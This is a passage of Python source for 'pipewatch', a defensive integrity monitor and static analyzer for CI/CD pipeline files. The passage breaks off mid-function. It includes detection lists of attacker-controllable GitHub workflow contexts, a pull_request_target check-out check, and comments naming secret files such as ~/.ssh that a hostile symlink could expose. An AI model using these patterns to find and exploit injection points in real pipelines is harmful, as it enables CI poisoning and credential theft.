"""
pipewatch — Integrity monitoring and static analysis for CI/CD pipelines


Usage:
  pipewatch baseline          # record HEAD as known-good
  pipewatch scan              # file diff + step fingerprints vs baseline
  pipewatch pin-audit         # flag unpinned GitHub Actions references
  pipewatch static            # static analysis — no baseline required
  pipewatch snapshot          # capture runner environment to JSON
  pipewatch env-diff <file>   # diff two runner environment snapshots
  pipewatch audit             # full audit: all checks combined
  pipewatch init-runner       # print runner monitoring step block
"""

from __future__ import annotations

import argparse
import difflib
import hashlib
import hmac as _hmac_mod
import json
import os
import posixpath
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

import yaml
from yaml.events import AliasEvent

__version__ = "0.9.0"

_BASELINE_FILE = "pw.bsl"
_OLD_BASELINE_FILE = ".pipewatch_baseline"
_BASELINE_SIG_FILE = _BASELINE_FILE + ".sig"
_ALLOWED_SIGNERS_ENV = "PIPEWATCH_ALLOWED_SIGNERS"
_DEFAULT_ALLOWED_SIGNERS = Path(".github") / "allowed_signers"
# OpenSSH detached signatures are ASCII-armored and tiny; an allowed-signers
# file is a few public keys. Both caps are generous but keep a hostile file
# from being slurped into memory.
_MAX_SIGNATURE_BYTES = 16_384
_MAX_ALLOWED_SIGNERS_BYTES = 262_144
_SIGN_NAMESPACE = "file"
_SNAPSHOT_FILE = ".pipewatch_env_snapshot.json"
# Full object name: 40 hex (SHA-1 repos) or 64 hex (SHA-256 repos).
_SHA_RE = re.compile(r"^(?:[0-9a-f]{40}|[0-9a-f]{64})$", re.IGNORECASE)
# Abbreviated-but-hex-only input accepted from the baseline file / --baseline;
# always resolved to a full commit SHA before it reaches a git command.
_HEX_RE = re.compile(r"^[0-9a-f]{4,64}$", re.IGNORECASE)
_STEP_FIELDS = ("uses", "run", "with", "env", "shell")

# Hard limits for reading/parsing pipeline files. A CI workflow is a small
# text file; anything past these bounds is either a mistake or an attack
# (symlink to a secret, alias bomb, multi-MB blob) and is refused rather
# than loaded into memory or expanded.
_MAX_PIPELINE_BYTES = 1_048_576      # 1 MiB per pipeline file
_MAX_BASELINE_BYTES = 65_536        # a baseline is a SHA or a tiny signed JSON blob
_MAX_YAML_NODES = 20_000            # composed nodes in one YAML document
_MAX_YAML_ALIASES = 50              # *alias references in one YAML document
_MAX_YAML_DEPTH = 100               # nesting depth of one YAML document
_MAX_CANON_DEPTH = 150              # deeper than the YAML loader's _MAX_YAML_DEPTH
_MAX_CANON_NODES = 25_000          # higher than the loader's _MAX_YAML_NODES: every
                                   # document the loader admits can be hashed in full
_MAX_FIELD_CHARS = _MAX_PIPELINE_BYTES  # no pipeline string is truncated in practice

_EXIT_FINDINGS = 1
_EXIT_ERROR = 2
_FAIL_ON_CHOICES = ("none", "info", "low", "medium", "high", "critical")
_TRACKED_TOOLS = [
    "python3", "python", "node", "npm", "pip", "pip3",
    "git", "curl", "wget", "docker", "kubectl", "terraform", "aws", "gcloud", "az",
]
_IGNORE_VARS: frozenset[str] = frozenset({
    "GITHUB_RUN_ID", "GITHUB_RUN_NUMBER", "GITHUB_SHA", "GITHUB_REF",
    "GITHUB_REF_NAME", "GITHUB_REF_TYPE", "GITHUB_HEAD_REF", "GITHUB_BASE_REF",
    "GITHUB_EVENT_NAME", "GITHUB_ACTOR", "GITHUB_ACTION", "GITHUB_JOB",
    "RUNNER_TEMP", "RUNNER_WORKSPACE", "GITHUB_WORKSPACE",
    "HOME", "TMPDIR", "TMP", "TEMP", "PWD", "_", "TERM", "SHLVL", "OLDPWD",
})
# Env var names whose raw value is structural rather than secret-bearing.
# Everything else is stored as a salted fingerprint in snapshots (see
# _snapshot_env_value).
_SAFE_ENV_VAR_RE = re.compile(
    r"^(?:PATH|HOME|SHELL|USER|LOGNAME|LANG|LANGUAGE|TERM|TZ|HOSTNAME"
    r"|PYTHONPATH|PYTHONHOME|VIRTUAL_ENV|JAVA_HOME|GOPATH|GOROOT"
    r"|CARGO_HOME|RUSTUP_HOME|NVM_DIR|NODE_PATH|LD_LIBRARY_PATH"
    r"|PKG_CONFIG_PATH|MANPATH|XDG_[A-Z_]+|LC_[A-Z]+"
    r"|RUNNER_OS|RUNNER_ARCH|CI|GITHUB_ACTIONS)$"
)
# scheme://userinfo@host -> scheme://***@host, so embedded passwords never
# reach a snapshot file or a finding's evidence.
_URL_USERINFO_RE = re.compile(r"(://)[^/@\s]+@")
_SEV_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
_ANSI = {
    "HIGH": "\033[91m", "CRITICAL": "\033[91m", "MEDIUM": "\033[93m",
    "LOW": "\033[94m", "INFO": "\033[0m", "RESET": "\033[0m",
}

# Static analysis patterns
# User-controlled context prefixes. Matched by plain substring search inside
# each ${{ ... }} expression (see _dangerous_contexts) -- deliberately not one
# big regex: `\$\{\{[^}]*...` backtracks quadratically on a hostile scalar.
_DANGEROUS_PREFIXES = (
    "github.event.pull_request.title",
    "github.event.pull_request.body",
    "github.event.pull_request.head.ref",
    "github.event.pull_request.head.label",
    "github.event.issue.title",
    "github.event.issue.body",
    "github.event.comment.body",
    "github.event.discussion.title",
    "github.event.discussion.body",
    "github.event.review.body",
    "github.event.review_comment.body",
    "github.event.workflow_run.head_branch",
    "github.event.workflow_run.display_title",
    "github.event.workflow_run.head_commit.message",
    "github.event.head_commit.message",
    "github.event.head_commit.author.name",
    "github.event.head_commit.author.email",
    "github.event.inputs.",
    "inputs.",
    "github.head_ref",
)
_COMMIT_CTX_PREFIX = "github.event.commits["
_COMMIT_CTX_SUFFIXES = ("].message", "].author.name", "].author.email")
_GH_HOSTED = re.compile(r"^(ubuntu|windows|macos)", re.IGNORECASE)
_UNSAFE_TRIGGERS = frozenset({
    "pull_request", "pull_request_target", "issues", "issue_comment",
    "pull_request_review", "pull_request_review_comment",
})
_GITLAB_RESERVED = frozenset({
    "stages", "variables", "include", "default", "workflow",
    "image", "services", "before_script", "after_script", "cache", "artifacts",
})
# owner/repo[/subdir] -- the only uses: refs that are GitHub-hosted actions.
_GITHUB_ACTION_RE = re.compile(r"^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(?:/[^@\s]*)?$")

# Jenkinsfile patterns (best-effort — Groovy DSL has no Python parser)
_JENKINS_STAGE = re.compile(r"stage\s*\(\s*['\"]([^'\"]+)['\"]\s*\)")
_JENKINS_SH = re.compile(
    r"\b(?:sh|bat)\s+(?:script:\s*)?(?:'''(.*?)'''|\"\"\"(.*?)\"\"\"|'([^']*)'|\"([^\"]*)\")",
    re.DOTALL,
)


# ── pipeline file discovery and safe loading ─────────────────────────────────

# One read per file per run: every detector sees the same bytes, and a file
# cannot change between the diff pass and the fingerprint pass (TOCTOU).
# Keyed by resolved absolute path so two repos sharing a relative path can
# never poison each other's entries.
_read_cache: dict[str, Optional[str]] = {}
# Files a detector wanted to read but refused to (symlink, oversized,
# unreadable, ...): surfaced as coverage-gap findings, never a silent skip.
_read_refusals: dict[str, tuple[Path, str]] = {}
# Files that were readable but could not be parsed within the YAML safety
# limits: also a coverage gap, not a clean result.
_parse_refusals: dict[str, tuple[Path, str]] = {}


def _reset_read_cache() -> None:
    _read_cache.clear()
    _read_refusals.clear()
    _parse_refusals.clear()


def _record_parse_refusal(path: Path, exc: yaml.YAMLError) -> None:
    reason = ("exceeds YAML safety limits" if isinstance(exc, _LimitExceeded)
              else "is not valid YAML")
    _parse_refusals[_cache_key(path)] = (path, reason)


def _cache_key(path: Path) -> str:
    try:
        return str(path.resolve(strict=False))
    except OSError:
        return str(path)


def _pipeline_path_refusal(path: Path, repo: Path) -> Optional[str]:
    """Why this pipeline candidate must not be read, or None when it is safe.

    Rejects symlinks, non-regular files, oversized files and anything whose
    resolved location escapes the repository (/proc/self/environ, ~/.ssh,
    ...). A path that does not exist is not a candidate at all.
    """
    try:
        st = path.lstat()
    except OSError:
        return None
    if stat.S_ISLNK(st.st_mode):
        return "is a symlink"
    if not stat.S_ISREG(st.st_mode):
        return "is not a regular file"
    if st.st_size > _MAX_PIPELINE_BYTES:
        return f"is larger than {_MAX_PIPELINE_BYTES} bytes"
    try:
        path.resolve(strict=True).relative_to(repo.resolve())
    except (OSError, ValueError):
        return "resolves outside the repository"
    return None


def _is_safe_pipeline_path(path: Path, repo: Path) -> bool:
    return _pipeline_path_refusal(path, repo) is None


def _read_pipeline_file(path: Path, repo: Path) -> Optional[str]:
    """Read a pipeline file once per run, safely and with a size cap.

    O_NOFOLLOW stops the final component being swapped for a symlink between
    the lstat check and the open; the fstat of the open descriptor is compared
    with the earlier lstat (dev+inode) so an intermediate-directory swap is
    caught too; at most _MAX_PIPELINE_BYTES is read. Returns None when the
    file is unsafe, unreadable or oversized and records the reason in
    _read_refusals.
    """
    key = _cache_key(path)
    if key in _read_cache:
        return _read_cache[key]
    content: Optional[str] = None
    refusal = _pipeline_path_refusal(path, repo)
    if refusal is None:
        fd = -1
        before = None
        try:
            before = path.lstat()
            fd = os.open(path, os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0)
                         | getattr(os, "O_NONBLOCK", 0))
        except OSError as e:
            refusal = f"could not be opened ({e.strerror or e})"
        if fd >= 0:
            try:
                after = os.fstat(fd)
                if (before.st_dev, before.st_ino) != (after.st_dev, after.st_ino):
                    refusal = "changed while it was being opened"
                elif not stat.S_ISREG(after.st_mode):
                    refusal = "is not a regular file"
                else:
                    with os.fdopen(fd, "rb") as fh:
                        fd = -1  # fdopen owns the descriptor now
                        data = fh.read(_MAX_PIPELINE_BYTES + 1)
                    if len(data) > _MAX_PIPELINE_BYTES:
                        refusal = f"is larger than {_MAX_PIPELINE_BYTES} bytes"
                    else:
                        content = data.decode("utf-8", errors="replace")
            except OSError as e:
                refusal = f"could not be read ({e.strerror or e})"
            finally:
                if fd >= 0:
                    os.close(fd)
    if refusal is not None:
        _read_refusals[key] = (path, refusal)
    _read_cache[key] = content
    return content


def _pipeline_candidates(repo: Path):
    base = repo / ".github" / "workflows"
    if base.is_dir():
        for pat in ("*.yml", "*.yaml"):
            yield from sorted(base.glob(pat))
    for name in ("Jenkinsfile", ".gitlab-ci.yml", ".gitlab-ci.yaml"):
        yield repo / name


def find_pipeline_files(repo: Path) -> list[Path]:
    found: list[Path] = []
    seen: set[Path] = set()
    for p in _pipeline_candidates(repo):
        if p in seen:
            continue
        try:
            p.lstat()  # existence without following a symlink
        except OSError:
            continue
        if _is_safe_pipeline_path(p, repo):
            seen.add(p)
            found.append(p)
    return found


def _refused_pipeline_files(repo: Path) -> list[tuple[str, str]]:
    """(relative path, reason) for every candidate that was not analyzed."""
    refused: dict[str, str] = {}
    for p in _pipeline_candidates(repo):
        reason = _pipeline_path_refusal(p, repo)
        if reason:
            refused[str(p.relative_to(repo))] = reason
    for path, reason in _read_refusals.values():
        try:
            rel = str(path.relative_to(repo))
        except ValueError:
            continue
        refused.setdefault(rel, reason)
    for path, reason in _parse_refusals.values():
        try:
            rel = str(path.relative_to(repo))
        except ValueError:
            continue
        refused.setdefault(rel, reason)
    return sorted(refused.items())


def _findings_from_refused_files(repo: Path) -> list[dict]:
    out = []
    for i, (rel, reason) in enumerate(_refused_pipeline_files(repo), 1):
        f = _finding(
            f"PW-GAP-{i:03d}", "INFO", "coverage-gap",
            f"Pipeline file not analyzed: {rel}",
            f"pipewatch refused to read '{rel}' because it {reason}. "
            "It was NOT analyzed: treat this as reduced visibility, not a clean result. "
            "Check the file manually before trusting this run.",
            rel, f"refused: {reason}",
        )
        f["non_scored"] = True
        out.append(f)
    return out


def _is_pipeline_path(path: str) -> bool:
    p = Path(path)
    if p.name in ("Jenkinsfile", ".gitlab-ci.yml", ".gitlab-ci.yaml"):
        return True
    # GitHub only reads direct children of .github/workflows -- a nested file
    # is not a workflow, so discovery and deletion tracking agree on 3 parts.
    return (len(p.parts) == 3 and p.parts[0] == ".github"
            and p.parts[1] == "workflows" and p.suffix in (".yml", ".yaml"))


# ── bounded YAML loading and shape guards ────────────────────────────────────

class _LimitExceeded(yaml.YAMLError):
    pass


class _BoundedSafeLoader(yaml.SafeLoader):
    """SafeLoader with hard caps on node count, alias count and depth.

    The alias cap is the one that matters: a sub-KB document can define
    anchors that double at each level, and the *constructed* object graph then
    expands exponentially when serialized even though the YAML text is tiny.
    Refusing the document up front is cheaper and safer than bounding every
    downstream consumer.
    """

    max_nodes = _MAX_YAML_NODES
    max_aliases = _MAX_YAML_ALIASES
    max_depth = _MAX_YAML_DEPTH

    def __init__(self, stream):
        super().__init__(stream)
        self._node_count = 0
        self._alias_count = 0
        self._depth = 0

    def compose_node(self, parent, index):
        if self.check_event(AliasEvent):
            self._alias_count += 1
            if self._alias_count > self.max_aliases:
                raise _LimitExceeded("YAML document has too many aliases")
        self._node_count += 1
        if self._node_count > self.max_nodes:
            raise _LimitExceeded("YAML document has too many nodes")
        self._depth += 1
        if self._depth > self.max_depth:
            self._depth -= 1
            raise _LimitExceeded("YAML document is nested too deeply")
        try:
            return super().compose_node(parent, index)
        finally:
            self._depth -= 1


def _load_yaml(content) -> object:
    """Bounded YAML load. Raises yaml.YAMLError for malformed, oversized or
    hostile documents (including RecursionError from deeply nested input)."""
    if not isinstance(content, str):
        return None
    try:
        return yaml.load(content, Loader=_BoundedSafeLoader)
    except RecursionError as e:
        raise yaml.YAMLError("YAML document is nested too deeply") from e


def _construct_yaml_bool(loader, node):
    """Boolean constructor that leaves YAML 1.1 spellings as strings.

    PyYAML resolves yes/no/on/off to bool, but GitHub Actions keeps them as
    strings and actions compare inputs against the literal "true". Keeping
    the original spelling makes ``lookup-only: yes`` (which saves a cache)
    behave differently from ``lookup-only: true`` (which does not).
    """
    value = loader.construct_scalar(node)
    lowered = value.strip().lower()
    if lowered == "true":
        return True
    if lowered == "false":
        return False
    return value


_BoundedSafeLoader.add_constructor("tag:yaml.org,2002:bool", _construct_yaml_bool)


class _TooComplex(Exception):
    pass


def _key_text(key) -> str:
    """Full, type-tagged mapping key for canonical hashing.

    Never truncated: two steps differing only in a key's tail must hash
    differently. Type-tagged so YAML `1:` and `'1':` stay distinct.
    """
    if isinstance(key, str):
        return "s:" + key
    if isinstance(key, bool):
        return f"b:{key}"
    if isinstance(key, (int, float)):
        return f"n:{key}"
    if key is None:
        return "null"
    return f"{type(key).__name__}:" + repr(key)[:1000]


def _canonical(obj, *, max_depth: int = _MAX_CANON_DEPTH,
               max_nodes: int = _MAX_CANON_NODES):
    """Depth- and size-bounded copy of parsed YAML, safe to json.dumps.

    Shared references (YAML aliases) are memoized by object identity and
    emitted as ``{"$ref": n}`` after their first occurrence, so a sub-KB
    alias bomb costs O(unique nodes) instead of exponentially expanding.
    The budget counts unique nodes visited, and is larger than the loader's
    own node cap, so any document the loader admits is hashed in full.
    """
    budget = [max_nodes]
    seen: dict[int, int] = {}

    def walk(x, depth):
        budget[0] -= 1
        if budget[0] < 0:
            raise _TooComplex()
        if depth > max_depth:
            return "<max-depth>"
        if isinstance(x, (dict, list, tuple)):
            oid = id(x)
            if oid in seen:
                return {"$ref": seen[oid]}
            seen[oid] = len(seen)
            if isinstance(x, dict):
                return {_key_text(k): walk(v, depth + 1) for k, v in x.items()}
            return [walk(v, depth + 1) for v in x]
        if isinstance(x, str):
            if len(x) > _MAX_FIELD_CHARS:
                # Keep full-value distinction without unbounded output.
                return f"<str:{hashlib.sha256(x.encode()).hexdigest()}:{len(x)}>"
            return x
        if isinstance(x, (int, float, bool)) or x is None:
            return x
        return str(x)[:200]

    return walk(obj, 0)


def _canonical_json(obj) -> str:
    try:
        return json.dumps(_canonical(obj), sort_keys=True, default=str)
    except (_TooComplex, RecursionError, ValueError):
        return json.dumps({"__too_complex__": True})


def _as_dict(value) -> dict:
    return value if isinstance(value, dict) else {}


def _as_list(value) -> list:
    return value if isinstance(value, list) else []


def _as_str(value) -> str:
    return value if isinstance(value, str) else ""


def _iter_jobs(doc):
    for job_name, job_def in _as_dict(_as_dict(doc).get("jobs")).items():
        yield str(job_name), _as_dict(job_def)


def _iter_steps(job_def):
    for idx, step in enumerate(_as_list(_as_dict(job_def).get("steps"))):
        if isinstance(step, dict):
            yield idx, step


# ── git helpers ───────────────────────────────────────────────────────────────

def _die(message: str):
    """Print a tool-level error (never a finding) and exit with the error code."""
    print(f"error: {message}", file=sys.stderr)
    sys.exit(_EXIT_ERROR)


def _require_commit_arg(commit: str) -> str:
    """Internal git boundaries only ever receive a resolved full SHA."""
    if not isinstance(commit, str) or not _SHA_RE.match(commit):
        _die(f"refusing to pass {str(commit)[:60]!r} to git: not a full commit SHA")
    return commit


def git_show(repo: Path, commit: str, path: str) -> Optional[str]:
    _require_commit_arg(commit)
    r = subprocess.run(["git", "show", f"{commit}:{path}"],
                       cwd=repo, capture_output=True, text=True,
                       encoding="utf-8", errors="replace")
    return r.stdout if r.returncode == 0 else None


def git_head(repo: Path) -> str:
    """Full HEAD commit SHA. A repo with no commits makes `git rev-parse HEAD`
    print the literal 'HEAD' and exit 128 -- checking only stdout (the old
    behavior) recorded 'HEAD' as the baseline, which every later scan then
    diffed against as if it were a commit."""
    r = subprocess.run(["git", "rev-parse", "--verify", "HEAD^{commit}"],
                       cwd=repo, capture_output=True, text=True,
                       encoding="utf-8", errors="replace")
    sha = r.stdout.strip()
    if r.returncode != 0 or not _SHA_RE.match(sha):
        _die("could not determine HEAD commit (unborn branch or not a git repository)")
    return sha


def git_deleted_pipeline_files(repo: Path, commit: str) -> list[str]:
    """Deleted pipeline paths since `commit`, parsed NUL-separated (-z) so a
    filename containing a newline survives git's quoting intact."""
    _require_commit_arg(commit)
    r = subprocess.run(
        ["git", "diff", "--name-status", "-z", "--diff-filter=D", commit, "HEAD", "--"],
        cwd=repo, capture_output=True, text=True,
        encoding="utf-8", errors="replace")
    if r.returncode != 0:
        return []
    fields = r.stdout.split("\0")
    out: list[str] = []
    i = 0
    while i < len(fields) and fields[i]:
        status = fields[i]
        if status[:1] in ("R", "C"):
            if i + 2 >= len(fields):
                break
            path, i = fields[i + 2], i + 3
        else:
            if i + 1 >= len(fields):
                break
            path, i = fields[i + 1], i + 2
        if status.startswith("D") and _is_pipeline_path(path):
            out.append(path)
    return out


# ── differ ────────────────────────────────────────────────────────────────────

@dataclass
class FileDiff:
    path: str
    status: str
    diff_lines: list[str] = field(default_factory=list)
    baseline_commit: Optional[str] = None
    parse_failed: bool = False


def _yaml_parse_failed(fpath: Path, content: str) -> bool:
    """True if this pipeline file's *current* content can't be YAML-parsed
    at all — used to distinguish 'couldn't be analyzed' from 'analyzed,
    nothing specific matched' in pipeline-file-change's description.
    Jenkinsfiles aren't YAML and are exempt (previewed via regex, not
    yaml.safe_load, elsewhere in this module)."""
    if fpath.name == "Jenkinsfile":
        return False
    try:
        _load_yaml(content)
        return False
    except yaml.YAMLError as e:
        _record_parse_refusal(fpath, e)
        return True


def diff_pipeline_files(repo: Path, baseline: str) -> list[FileDiff]:
    results = []
    for fpath in find_pipeline_files(repo):
        rel = str(fpath.relative_to(repo))
        current = _read_pipeline_file(fpath, repo)
        if current is None:
            continue
        base = git_show(repo, baseline, rel)
        parse_failed = _yaml_parse_failed(fpath, current)
        if base is None:
            results.append(FileDiff(rel, "added", list(difflib.unified_diff(
                [], current.splitlines(keepends=True),
                fromfile=f"{rel} (not in baseline)", tofile=f"{rel} (current)")),
                baseline, parse_failed))
        elif base != current:
            results.append(FileDiff(rel, "modified", list(difflib.unified_diff(
                base.splitlines(keepends=True), current.splitlines(keepends=True),
                fromfile=f"{rel} @ {baseline}", tofile=f"{rel} (current)")),
                baseline, parse_failed))
    for path in git_deleted_pipeline_files(repo, baseline):
        results.append(FileDiff(path, "deleted", baseline_commit=baseline))
    return results


# ── step fingerprinting ───────────────────────────────────────────────────────

def hash_step(step: dict) -> str:
    """Hash the security-relevant fields of a GitHub Actions step."""
    step = _as_dict(step)
    canon = _canonical_json({k: step[k] for k in _STEP_FIELDS if k in step})
    return hashlib.sha256(canon.encode()).hexdigest()[:16]


def _hash_content(content) -> str:
    """Hash arbitrary content (for GitLab CI / Jenkinsfile where field names vary)."""
    return hashlib.sha256(_canonical_json(content).encode()).hexdigest()[:16]


@dataclass
class _StepFp:
    """One step's fingerprint under a stable identity key.

    `index` is the step's position in this version of the file, carried so
    the finding can still point at step[n] even though the identity key is
    not index-based.
    """
    name: Optional[str]
    fingerprint: str
    index: int


def _step_label(step: dict) -> str:
    """Stable-ish human identity for a step: name, then uses, then run line."""
    name = _as_str(step.get("name")).strip()
    if name:
        return name[:200]
    uses = _as_str(step.get("uses")).strip()
    if uses:
        return uses[:200]
    run = _as_str(step.get("run"))
    first = next((ln.strip() for ln in run.splitlines() if ln.strip()), "")
    return first[:200]


def _identity_key(job: str, label: str, idx: int, seen: dict) -> tuple:
    """Key by identity, not position, so inserting a step does not shift every
    later step's fingerprint. Duplicate labels get an occurrence counter."""
    base = (job, label or f"#{idx}")
    occurrence = seen.get(base, 0)
    seen[base] = occurrence + 1
    return (*base, occurrence)


def _fingerprints(content: str) -> dict[tuple, _StepFp]:
    """GitHub Actions: keyed by (job, step identity, occurrence)."""
    try:
        doc = _load_yaml(content)
    except yaml.YAMLError:
        return {}
    out: dict[tuple, _StepFp] = {}
    seen: dict[tuple, int] = {}
    for job, job_def in _iter_jobs(doc):
        for idx, step in _iter_steps(job_def):
            key = _identity_key(job, _step_label(step), idx, seen)
            out[key] = _StepFp(
                _as_str(step.get("name")) or None, hash_step(step), idx)
    return out


def _fingerprints_gitlab(content: str) -> dict[tuple, _StepFp]:
    """GitLab CI: top-level jobs, fingerprint before_script/script/after_script blocks."""
    try:
        doc = _load_yaml(content)
    except yaml.YAMLError:
        return {}
    out: dict[tuple, _StepFp] = {}
    for job_name, job_def in _as_dict(doc).items():
        job_name = str(job_name)
        if job_name.startswith(".") or job_name in _GITLAB_RESERVED:
            continue
        job_def = _as_dict(job_def)
        for idx, block_name in enumerate(("before_script", "script", "after_script")):
            if block_name in job_def:
                out[(job_name, block_name, 0)] = _StepFp(
                    block_name, _hash_content(job_def[block_name]), idx)
    return out


def _fingerprints_jenkinsfile(content: str) -> dict[tuple, _StepFp]:
    """Jenkinsfile: best-effort regex extraction of stage/sh/bat blocks."""
    out: dict[tuple, _StepFp] = {}
    stages = list(_JENKINS_STAGE.finditer(content))
    seen: dict[str, int] = {}
    for i, stage_match in enumerate(stages):
        stage_name = stage_match.group(1)
        start = stage_match.start()
        end = stages[i + 1].start() if i + 1 < len(stages) else len(content)
        chunk = content[start:end]
        commands = []
        for m in _JENKINS_SH.finditer(chunk):
            cmd = next((g for g in m.groups() if g is not None), "")
            commands.append(cmd.strip())
        occurrence = seen.get(stage_name, 0)
        seen[stage_name] = occurrence + 1
        out[(stage_name, "stage", occurrence)] = _StepFp(
            stage_name, _hash_content({"run": commands, "stage": stage_name}), 0)
    return out


@dataclass
class StepChange:
    path: str
    job: str
    step_index: int
    step_name: Optional[str]
    baseline_fp: Optional[str]
    current_fp: Optional[str]
    status: str
    step_preview: Optional[str] = None  # human-readable hint: uses/run first line/name
    parse_failed: bool = False
    # True if THIS "removed" reading is an artifact of the current file failing
    # to parse (cur_doc == {}), not a real edit. Only meaningful when
    # status == "removed" — see diff_fingerprints.


def _preview_step(step: dict) -> str:
    """Return a one-line description of a GitHub Actions step."""
    if not isinstance(step, dict):
        return ""
    uses = step.get("uses")
    if uses is not None:
        return f"uses={uses}"
    run = step.get("run")
    if run is not None:
        first = next((ln.strip() for ln in str(run).splitlines() if ln.strip()), "")
        return f"run={(first[:80] + '…') if len(first) > 80 else first}"
    if step.get("name") is not None:
        return f"name={step['name']}"
    return ""


def _preview_gitlab_block(doc: dict, job: str, block_name: str) -> str:
    """Return first command from a GitLab before_script/script/after_script block."""
    job_def = _as_dict(doc).get(job)
    if not isinstance(job_def, dict):
        return ""
    cmds = job_def.get(block_name, [])
    if isinstance(cmds, list) and cmds:
        first = str(cmds[0]).strip()
        return f"{block_name}={(first[:80] + '…') if len(first) > 80 else first}"
    return block_name


def _preview_jenkins_stage(content: str, stage_name: str) -> str:
    """Return first sh/bat command from a Jenkinsfile stage (best-effort, regex-based)."""
    stages = list(_JENKINS_STAGE.finditer(content))
    for i, m in enumerate(stages):
        if m.group(1) != stage_name:
            continue
        start = m.start()
        end = stages[i + 1].start() if i + 1 < len(stages) else len(content)
        sh_match = _JENKINS_SH.search(content[start:end])
        if sh_match:
            cmd = next((g for g in sh_match.groups() if g is not None), "").strip()
            if cmd:
                return f"sh={(cmd[:80] + '…') if len(cmd) > 80 else cmd}"
        return f"stage={stage_name}"
    return ""


def _fps_for_file(fpath: Path, rel: str, content: str) -> dict[tuple, _StepFp]:
    if fpath.name == "Jenkinsfile":
        return _fingerprints_jenkinsfile(content)
    if fpath.name in (".gitlab-ci.yml", ".gitlab-ci.yaml"):
        return _fingerprints_gitlab(content)
    return _fingerprints(content)


def diff_fingerprints(repo: Path, baseline: str) -> list[StepChange]:
    changes = []
    for fpath in find_pipeline_files(repo):
        rel = str(fpath.relative_to(repo))
        current_content = _read_pipeline_file(fpath, repo)
        if current_content is None:
            continue
        base_content = git_show(repo, baseline, rel)
        cur = _fps_for_file(fpath, rel, current_content)
        bas = _fps_for_file(fpath, rel, base_content) if base_content else {}

        is_jenkins = fpath.name == "Jenkinsfile"
        is_gitlab = fpath.name in (".gitlab-ci.yml", ".gitlab-ci.yaml")

        try:
            cur_doc = {} if is_jenkins else _as_dict(_load_yaml(current_content))
            cur_parse_failed = False
        except yaml.YAMLError as e:
            if not is_jenkins:
                _record_parse_refusal(fpath, e)
            cur_doc = {}
            cur_parse_failed = not is_jenkins
        try:
            bas_doc = {} if is_jenkins or not base_content else _as_dict(_load_yaml(base_content))
        except yaml.YAMLError:
            bas_doc = {}

        def _get_preview(key: tuple, step_idx: int, from_baseline: bool) -> str:
            job_name = key[0]
            if is_jenkins:
                return _preview_jenkins_stage(current_content, job_name)
            doc = bas_doc if from_baseline else cur_doc
            if is_gitlab:
                return _preview_gitlab_block(doc, job_name, key[1])
            steps = _as_list(_as_dict(_as_dict(doc.get("jobs")).get(job_name)).get("steps"))
            step = steps[step_idx] if step_idx < len(steps) else {}
            return _preview_step(step)

        for key in sorted(set(cur) | set(bas), key=str):
            c, b = cur.get(key), bas.get(key)
            job_name = key[0]
            step_idx = c.index if c else (b.index if b else 0)
            preview = _get_preview(key, step_idx, from_baseline=c is None)
            if b is None:
                changes.append(StepChange(rel, job_name, step_idx, c.name if c else None,
                                          None, c.fingerprint if c else None, "added", preview))
            elif c is None:
                changes.append(StepChange(rel, job_name, step_idx, b.name, b.fingerprint, None,
                                          "removed", preview, parse_failed=cur_parse_failed))
            elif c.fingerprint != b.fingerprint:
                changes.append(StepChange(rel, job_name, step_idx, c.name, b.fingerprint,
                                          c.fingerprint, "modified", preview))
    return changes


# ── static analysis ───────────────────────────────────────────────────────────

def _load_workflow_docs(repo: Path) -> dict[str, dict]:
    """Load all GitHub Actions workflow files → {rel_path: parsed_doc}

    Uses the same safe, capped, one-read-per-run file path as every other
    detector, and the same bounded YAML loader. Unparseable or hostile files
    are skipped here (other detectors surface them as parse-failure findings).
    """
    docs = {}
    for fpath in find_pipeline_files(repo):
        rel = str(fpath.relative_to(repo))
        p = Path(rel)
        if not (len(p.parts) == 3 and p.parts[0] == ".github" and p.parts[1] == "workflows"
                and p.suffix in (".yml", ".yaml")):
            continue
        content = _read_pipeline_file(fpath, repo)
        if content is None:
            continue
        try:
            doc = _load_yaml(content)
        except yaml.YAMLError as e:
            _record_parse_refusal(fpath, e)
            continue
        if isinstance(doc, dict):
            docs[rel] = doc
    return docs


def _get_triggers(doc) -> dict:
    """Parse `on:` block.

    YAML 1.1 parsers can read the bare `on` key as boolean True; the bounded
    loader keeps that spelling as the string "on", but both are accepted.
    """
    doc = _as_dict(doc)
    on = doc.get("on")
    if on is None:
        on = doc.get(True)
    if isinstance(on, str):
        return {on: {}}
    if isinstance(on, list):
        return {t: {} for t in on if isinstance(t, str)}
    return _as_dict(on)


def _check_pr_target_misuse(docs: dict[str, dict]) -> list[dict]:
    """Flag pull_request_target workflows that check out and execute PR head code."""
    findings = []
    # Anchor with $ so this doesn't match actions/checkout-something-else.
    checkout_re = re.compile(r"actions/checkout(@[^@]+)?$")
    pr_head_re = re.compile(r"github\.event\.pull_request\.head|github\.head_ref", re.IGNORECASE)
    for path, doc in docs.items():
        if "pull_request_target" not in _get_triggers(doc):
            continue
        for job_name, job_def in _iter_jobs(doc):
            for idx, step in _iter_steps(job_def):
                uses = _as_str(step.get("uses"))
                if not checkout_re.match(uses):
                    continue
                with_block = _canonical_json(step.get("with") or {})
                if pr_head_re.search(with_block):
                    findings.append(_finding(
                        f"PW-PRT-{len(findings)+1:03d}", "HIGH",
                        "pull-request-target",
                        f"pull_request_target checks out PR head: {path}::{job_name}::step[{idx}]",
                        "pull_request_target runs with write permissions against the base branch. "
                        "Checking out and executing PR head code hands arbitrary code execution to "
                        "the PR author — this is the pattern behind numerous CI poisoning attacks.",
                        f"{path}::{job_name}::step[{idx}]",
                        f"uses={uses}  with={with_block[:120]}",
                    ))
    return findings


def _context_at(expr: str, prefix: str) -> Optional[str]:
    """The context token starting at `prefix` (extended past a trailing dot)."""
    i = expr.find(prefix)
    if i < 0:
        return None
    end = i + len(prefix)
    if prefix.endswith("."):
        while end < len(expr) and (expr[end].isalnum() or expr[end] in "_-"):
            end += 1
    return expr[i:end]


def _commit_contexts(expr: str) -> list[str]:
    out = []
    start = 0
    while True:
        i = expr.find(_COMMIT_CTX_PREFIX, start)
        if i < 0:
            return out
        close = expr.find("]", i)
        if close < 0:
            return out
        for suffix in _COMMIT_CTX_SUFFIXES:
            if expr.startswith(suffix, close):
